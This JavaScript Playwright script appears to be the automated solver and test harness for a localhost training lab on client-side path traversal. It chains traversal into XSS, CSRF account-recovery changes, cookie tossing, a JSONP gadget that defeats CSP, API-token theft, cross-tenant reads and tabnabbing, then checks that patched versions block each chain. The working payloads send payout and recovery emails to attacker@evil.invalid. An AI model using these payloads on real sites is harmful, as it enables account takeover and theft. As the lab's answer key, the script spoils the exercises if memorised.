import assert from 'node:assert/strict';
import { chromium, request } from '@playwright/test';

const port = process.env.LAB_PORT ?? '57463';
const base = `http://localhost:${port}`;
const browser = await chromium.launch({ args: ['--no-sandbox'] });

try {
  const context = await browser.newContext();
  // Keep scripted solves out of the user's practice tracker.
  await context.addInitScript(() => localStorage.setItem('chainlab.tracking', 'off'));
  const page = await context.newPage();

  const enc = encodeURIComponent;
  const sibling = 'http://localhost:57464';
  const PAYOUT_BIO = '<img src=x onerror="fetch(\'/ledger/api/account\').then(r=>r.json()).then(a=>fetch(\'/ledger/api/account/payout\',{method:\'POST\',headers:{\'Content-Type\':\'application/json\',\'X-CSRF-Token\':a.csrf},body:JSON.stringify({email:\'attacker@evil.invalid\'})}))">';
  const ALERT_HTML = '<img src=x onerror=alert(document.domain)>';

  // Fresh Ledger state, then sign in as alice on the given origin.
  async function ledgerStart(p, level, origin = base) {
    await p.goto(`${origin}/level${level}`);
    await p.waitForSelector('#ledger-login:not([hidden]), #ledger-signout:not([hidden])');
    await p.evaluate(() => fetch('/ledger/api/reset', { method: 'POST' }));
    await p.reload();
    await p.waitForSelector('#ledger-login:not([hidden])');
    await p.click('#ledger-signin');
    await p.waitForSelector('#ledger-signout:not([hidden])');
  }
  // mallory edits her vendor profile (the portal needs no Ledger session).
  async function plant(p, fields) {
    const status = await p.evaluate(async (body) => (await fetch('/ledger/api/vendor-portal', {
      method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body),
    })).status, fields);
    assert.equal(status, 200);
  }
  async function expectFlag(p, flag) {
    await p.waitForFunction((f) => document.querySelector('#ledger-flag:not([hidden])')?.textContent.includes(f), flag);
    // The guide panel spots the revealed flag and marks the level complete.
    await p.waitForFunction((f) => document.querySelector('#guide-solved:not([hidden])')?.textContent.includes(f), flag);
  }
  const ledgerAccount = (p) => p.evaluate(async () => (await fetch('/ledger/api/account')).json());

  // Level 1 — read CSPT onto mallory's payment record (planted through the portal UI).
  await ledgerStart(page, 1);
  await page.goto(`${base}/vendor`);
  await page.waitForFunction(() => document.querySelector('#vendor-payto').value !== '');
  await page.fill('#vendor-payto', 'GB00 EVIL 6666 6666 6666 66');
  await page.click('#vendor-save');
  await page.waitForFunction(() => document.querySelector('#vendor-result').textContent === 'Saved.');
  await page.goto(`${base}/level1?invoice=${enc('../vendors/mallory/payment')}`);
  await expectFlag(page, 'LAB{ledger-payee-spoof}');
  assert.match(await page.textContent('.ledger-fields'), /GB00 EVIL 6666/);
  assert.match(await page.textContent('#inspector-rows'), /\/ledger\/api\/vendors\/mallory\/payment/);
  assert.match(await page.textContent('#inspector-mode'), /Full view/);
  console.log('ledger1 ok');

  // Level 2 — planted bio HTML through the notes loader; `?` drops the /notes suffix.
  await ledgerStart(page, 2);
  await plant(page, { bio: ALERT_HTML });
  await page.goto(`${base}/level2?invoice=${enc('../vendors/mallory/bio?')}`);
  await expectFlag(page, 'LAB{ledger-planted-html-xss}');
  console.log('ledger2 ok');

  // Level 3 — path-segment source, bio XSS changes the payout email.
  await ledgerStart(page, 3);
  await plant(page, { bio: PAYOUT_BIO });
  await page.goto(`${base}/level3/invoices/${enc('../vendors/mallory/bio?')}`);
  await expectFlag(page, 'LAB{ledger-xss-payout-takeover}');
  assert.equal((await ledgerAccount(page)).payout, 'attacker@evil.invalid');
  console.log('ledger3 ok');

  // Level 4 — CSPT2CSRF: the approve POST lands on recovery, which reads ?email=.
  await ledgerStart(page, 4);
  await page.goto(`${base}/level4?approve=${enc('../account/recovery?email=attacker@evil.invalid&x=')}`);
  await expectFlag(page, 'LAB{ledger-cspt2csrf-recovery}');
  assert.equal((await ledgerAccount(page)).recovery, 'attacker@evil.invalid');
  console.log('ledger4 ok');

  // Level 5 — prefix check passes, SSO bounce redirects the fetch to sibling-host HTML.
  await ledgerStart(page, 5);
  await plant(page, { statusHtml: ALERT_HTML, bio: ALERT_HTML });
  await page.goto(`${base}/level5?invoice=${enc(`../vendors/mallory/bio?`)}`);
  await page.waitForFunction(() => document.querySelector('#ledger-notes')?.textContent.includes('<img'));
  await page.goto(`${base}/level5?invoice=${enc(`../sso/return?next=${sibling}/status/mallory&x=`)}`);
  await expectFlag(page, 'LAB{ledger-redirect-hop-xss}');
  assert.match(await page.textContent('#inspector-mode'), /Requests only/);
  assert.match(await page.textContent('#inspector-rows'), /localhost:57464\/status\/mallory/);
  console.log('ledger5 ok');

  // Level 6 — `..` filter and resolved-prefix check miss encoded dots and slash.
  await ledgerStart(page, 6);
  await plant(page, { bio: ALERT_HTML });
  await page.goto(`${base}/level6?invoice=${enc('../vendors/mallory/bio?')}`);
  await page.waitForFunction(() => document.querySelector('#ledger-notes')?.textContent.includes('Rejected'));
  await page.goto(`${base}/level6?invoice=${enc('%2e%2e%2Fvendors%2Fmallory%2Fbio?')}`);
  await expectFlag(page, 'LAB{ledger-encoded-slash-xss}');
  console.log('ledger6 ok');

  // Level 7 — the edge blocks the support API; double-encoded dots reach it from the ack POST.
  const edge = 'http://proxy:57465';
  await ledgerStart(page, 7, edge);
  const edgeBlock = await page.evaluate(async () => (await fetch('/ledger/api/internal/recovery-override?email=a@b.c', { method: 'POST' })).status);
  assert.equal(edgeBlock, 403);
  await page.goto(`${edge}/level7?ack=${enc('%252e%252e/internal/recovery-override?email=attacker@evil.invalid&x=')}`);
  await expectFlag(page, 'LAB{ledger-edge-double-decode}');
  assert.equal((await ledgerAccount(page)).recovery, 'attacker@evil.invalid');
  console.log('ledger7 ok');

  // Level 8 — alice only opens mallory's status page; it tosses the widget cookie.
  await ledgerStart(page, 8);
  await plant(page, {
    bio: PAYOUT_BIO,
    statusHtml: `<script>document.cookie = 'ledger_widget=../vendors/mallory/bio?; Path=/'; location = '${base}/level8';</script>`,
  });
  await page.goto(`${sibling}/status/mallory`);
  await page.waitForURL(`${base}/level8`);
  await expectFlag(page, 'LAB{ledger-cookie-source-ato}');
  assert.equal(await page.isHidden('#inspector-rows'), true);
  assert.equal((await ledgerAccount(page)).payout, 'attacker@evil.invalid');
  console.log('ledger8 ok');

  // Level 9 — second-order: mallory's stored slug becomes the "seen" POST path.
  await ledgerStart(page, 9);
  await plant(page, { slug: '../account/recovery?email=attacker@evil.invalid&x=' });
  await page.goto(`${base}/level9?invoice=1002`);
  await expectFlag(page, 'LAB{ledger-second-order-csrf}');
  assert.equal((await ledgerAccount(page)).recovery, 'attacker@evil.invalid');
  console.log('ledger9 ok');

  // Level 10 — every chain stops.
  await ledgerStart(page, 10);
  await plant(page, { bio: PAYOUT_BIO, slug: '../account/recovery?email=attacker@evil.invalid&x=' });
  await page.goto(`${base}/level10?invoice=${enc('../vendors/mallory/payment')}`);
  await page.waitForFunction(() => document.querySelector('#ledger-view').textContent.includes('Unknown invoice'));
  await page.goto(`${base}/level10?approve=${enc('../account/recovery?email=attacker@evil.invalid&x=')}`);
  await page.waitForFunction(() => document.querySelector('#ledger-view').textContent.includes('Unknown invoice'));
  // Cookie toss (L8) and second-order slug (L9) together: bio widget and "seen" POST.
  await page.evaluate(() => { document.cookie = 'ledger_widget=../vendors/mallory/bio?; Path=/'; });
  await page.goto(`${base}/level10?invoice=1002`);
  await page.waitForFunction(() => document.querySelector('#ledger-notes')?.textContent.length > 0);
  await page.waitForFunction(() => document.querySelector('#ledger-widget')?.textContent.length > 0);
  const patched = await page.evaluate(async () => ({
    encoded: (await fetch('/ledger/api/invoices/%2e%2e%2Fvendors%2Fmallory%2Fbio')).status,
    redirect: (await fetch('/ledger/api/sso/return?next=http://localhost:57464/status/mallory')).status,
  }));
  assert.deepEqual(patched, { encoded: 400, redirect: 400 });
  const patchedAccount = await ledgerAccount(page);
  assert.equal(patchedAccount.payout, 'payouts@acme.test');
  assert.equal(patchedAccount.recovery, 'alice.recovery@acme.test');
  assert.equal(await page.isHidden('#ledger-flag'), true);
  console.log('ledger10 ok: every replayed chain stops');

  // Hardened H1 — encoded slashes pass both path checks.
  await page.goto(`${base}/hard1`);
  await page.waitForSelector('#login-card:not([hidden]), #tool:not([hidden])');
  if (await page.isVisible('#login-card')) {
    await page.fill('#username', 'alice');
    await page.fill('#password', 'alice');
    await page.click('#login-submit');
    await page.waitForSelector('#tool:not([hidden])');
  }
  await page.fill('#doc', '..%2finternal%2fhard-secret');
  await page.click('#load');
  await page.waitForFunction(() => /LAB\{/.test(document.querySelector('#output').textContent));
  console.log('hard1 ok:', (await page.textContent('#output')).trim());

  // Hardened H2 — CSP + same-origin JSONP script gadget.
  await page.goto(`${base}/hard2`);
  await page.waitForSelector('#tool:not([hidden])');
  const hard2Callback = "(async()=>{const f=await (await fetch('/api/lab/flags/hard2')).json();const b=document.getElementById('xss-banner');b.hidden=false;b.textContent='Script executed — '+f.flag;})()//";
  await page.fill('#widget', `..%2f..%2fapi%2fhard2%2fjsonp?cb=${encodeURIComponent(hard2Callback)}`);
  await page.click('#load-widget');
  await page.waitForFunction(() => {
    const banner = document.querySelector('#xss-banner');
    return banner && !banner.hidden && /LAB\{/.test(banner.textContent);
  });
  console.log('hard2 ok:', (await page.textContent('#xss-banner')).trim());

  // Hardened H3 — modern endpoint re-auth holds; the legacy route does not.
  await page.goto(`${base}/hard3`);
  await page.waitForSelector('#tool:not([hidden])');
  const modernStatus = await page.evaluate(async () => {
    const response = await fetch('/api/account/recovery-v2', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ recoveryEmail: 'modern@example.invalid' }),
    });
    return response.status;
  });
  assert.equal(modernStatus, 403);
  const hard3Callback = "(async()=>{const r=await fetch('/api/account/recovery-legacy',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recoveryEmail:'attacker@evil.invalid'})});const d=await r.json();const b=document.getElementById('xss-banner');b.hidden=false;b.textContent='Legacy endpoint used → '+d.recoveryEmail+' — '+d.flag;})()//";
  await page.fill('#widget', `..%2f..%2fapi%2fhard3%2fjsonp?cb=${encodeURIComponent(hard3Callback)}`);
  await page.click('#load-widget');
  await page.waitForFunction(() => {
    const banner = document.querySelector('#xss-banner');
    return banner && !banner.hidden && /LAB\{/.test(banner.textContent);
  });
  const hardAccount = await page.evaluate(async () => (await fetch('/api/account')).json());
  assert.equal(hardAccount.recoveryEmail, 'attacker@evil.invalid');
  console.log('hard3 ok:', (await page.textContent('#xss-banner')).trim());

  // H4 — COOP isolation depends on the response; traversal selects a legacy route.
  await page.goto(`${base}/hard4`);
  await page.waitForSelector('#support-token');
  const openerToken = (await page.textContent('#support-token')).trim();

  await page.fill('#channel', 'chat');
  const [isolatedHelp] = await Promise.all([
    context.waitForEvent('page'),
    page.click('#open-help'),
  ]);
  await isolatedHelp.waitForLoadState();
  await isolatedHelp.waitForFunction(() => document.querySelector('#coop-check').textContent.includes('isolated'));
  assert.equal(await isolatedHelp.evaluate(() => window.opener === null), true);
  await isolatedHelp.close();

  await page.fill('#channel', '..%2fcompat%2fhelp');
  const [legacyHelp] = await Promise.all([
    context.waitForEvent('page'),
    page.click('#open-help'),
  ]);
  await legacyHelp.waitForLoadState();
  await legacyHelp.waitForFunction(() => document.querySelector('#coop-check').textContent.includes('window.opener is available'));
  await page.waitForFunction(() => document.querySelector('#coop-status').textContent.includes('LAB{cspt-coop-opener}'));
  const coopStatus = await page.textContent('#coop-status');
  assert.ok(coopStatus.includes(openerToken), 'the popup read the opener token');
  assert.equal(await legacyHelp.evaluate(() => window.opener !== null), true);
  await legacyHelp.close();
  await page.waitForFunction(() => document.querySelector('#guide-solved:not([hidden])')?.textContent.includes('LAB{cspt-coop-opener}'));
  console.log('hard4 ok:', coopStatus.trim());

  // Harbor SaaS — cross-tenant read and CSPT -> script gadget -> token takeover.
  const saasBase = 'http://localhost:57466';
  await page.goto(`${saasBase}/login`);
  await page.fill('#username', 'alice');
  await page.fill('#password', 'alice');
  await page.click('#login-submit');
  await page.waitForFunction(() => document.querySelector('#view h1')?.textContent === 'Dashboard');

  const globexDoc = encodeURIComponent('..%2fv1%2Forgs%2Fglobex%2Fdocuments%2Fdoc_2001');
  await page.goto(`${saasBase}/?view=documents&doc=${globexDoc}`);
  await page.waitForFunction(() => document.querySelector('#view').textContent.includes('Globex — M&A draft'));
  console.log('harbor cross-tenant ok');

  const saasCallback = "(async()=>{const t=await fetch('/api/settings/tokens',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({name:'xss'})}).then(r=>r.json());const r=await fetch('/api/v1/settings/recovery',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recoveryEmail:'attacker@evil.invalid'})}).then(x=>x.json());window.__harborToken=t.token;const b=document.getElementById('xss-banner');if(b){b.hidden=false;b.textContent='XSS · token '+t.token+' · recovery '+r.recoveryEmail;}})()//";
  const harborWidget = encodeURIComponent(`..%2fv1%2Flegacy%2Fjsonp.js?cb=${encodeURIComponent(saasCallback)}`);
  await page.goto(`${saasBase}/?view=integrations&widget=${harborWidget}`);
  await page.waitForFunction(() => window.__harborToken);
  const harborToken = await page.evaluate(() => window.__harborToken);
  assert.match(harborToken, /^hrb_/);
  const anonymous = await request.newContext();
  const tokenMe = await anonymous.get(`${saasBase}/api/v1/me`, {
    headers: { Authorization: `Bearer ${harborToken}` },
  });
  assert.equal(tokenMe.status(), 200);
  assert.equal((await tokenMe.json()).username, 'alice');
  await anonymous.dispose();
  const harborSettings = await page.evaluate(async () => (await fetch('/api/settings')).json());
  assert.equal(harborSettings.recoveryEmail, 'attacker@evil.invalid');
  console.log('harbor token takeover ok:', (await page.textContent('#xss-banner')).trim());

  // Harbor v1 — CSPT to the legacy redirect, then reverse tabnabbing via the share preview.
  const tabnabTarget = 'http://localhost:57464/tabnab';
  const sharePayload = `..%2fv1%2Flegacy%2Fredirect?url=${encodeURIComponent(tabnabTarget)}`;
  await page.goto(`${saasBase}/?view=documents&share=${encodeURIComponent(sharePayload)}`);
  const [sharePopup] = await Promise.all([
    page.context().waitForEvent('page'),
    page.click('#open-share'),
  ]);
  await page.waitForURL(/\/tabnapped/);
  await page.waitForFunction(() => document.body.textContent.includes('LAB{harbor-open-redirect-tabnabbing}'));
  await sharePopup.close();
  console.log('harbor redirect tabnabbing ok');

  // Harbor v2 — the workspace fix is applied and shown before login.
  const v2Context = await browser.newContext();
  const v2 = await v2Context.newPage();
  await v2.goto(`${saasBase}/login`);
  await v2.selectOption('#version', '2');
  await v2.waitForFunction(() => document.querySelector('#version-notes').textContent.includes('session workspace'));
  await v2.fill('#username', 'alice');
  await v2.fill('#password', 'alice');
  await v2.click('#login-submit');
  await v2.waitForFunction(() => document.querySelector('#view h1')?.textContent === 'Dashboard');
  await v2.goto(`${saasBase}/?view=documents&doc=${globexDoc}`);
  await v2.waitForFunction(() => document.querySelector('#view').textContent.includes('Document unavailable'));
  assert.equal((await v2.textContent('#view')).includes('Globex — M&A draft'), false);
  await v2Context.close();
  console.log('harbor v2 workspace fix ok');

  // Harbor v3 — widget allowlist, JSONP disabled, token creation needs re-auth.
  const v3Context = await browser.newContext();
  const v3 = await v3Context.newPage();
  await v3.goto(`${saasBase}/login`);
  await v3.selectOption('#version', '3');
  await v3.waitForFunction(() => document.querySelector('#version-notes').textContent.includes('allowlisted'));
  await v3.fill('#username', 'alice');
  await v3.fill('#password', 'alice');
  await v3.click('#login-submit');
  await v3.waitForFunction(() => document.querySelector('#view h1')?.textContent === 'Dashboard');
  const v3TokenStatus = await v3.evaluate(async () => (await fetch('/api/settings/tokens', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'v3' }),
  })).status);
  assert.equal(v3TokenStatus, 403);
  const v3JsonpStatus = await v3.evaluate(async () => (await fetch('/api/v1/legacy/jsonp.js?cb=cb')).status);
  assert.equal(v3JsonpStatus, 403);
  const v3RedirectStatus = await v3.evaluate(async () => (await fetch(
    '/api/v1/legacy/redirect?url=' + encodeURIComponent('http://localhost:57464/tabnab'),
  )).status);
  assert.equal(v3RedirectStatus, 400);
  await v3.goto(`${saasBase}/?view=integrations&widget=${harborWidget}`);
  await v3.waitForFunction(() => document.querySelector('#widget-status')?.textContent.includes('Unknown integration'));
  assert.equal(await v3.evaluate(() => window.__harborToken), undefined);
  await v3Context.close();
  console.log('harbor v3 fixes ok');

  // Fixes guide renders.
  await page.goto(`${base}/fixes`);
  const fixes = await page.textContent('main');
  assert.match(fixes, /always rotate/i);
  assert.match(fixes, /HttpOnly/);
  console.log('fixes page ok');

  console.log('all levels verified');
} finally {
  await browser.close();
}
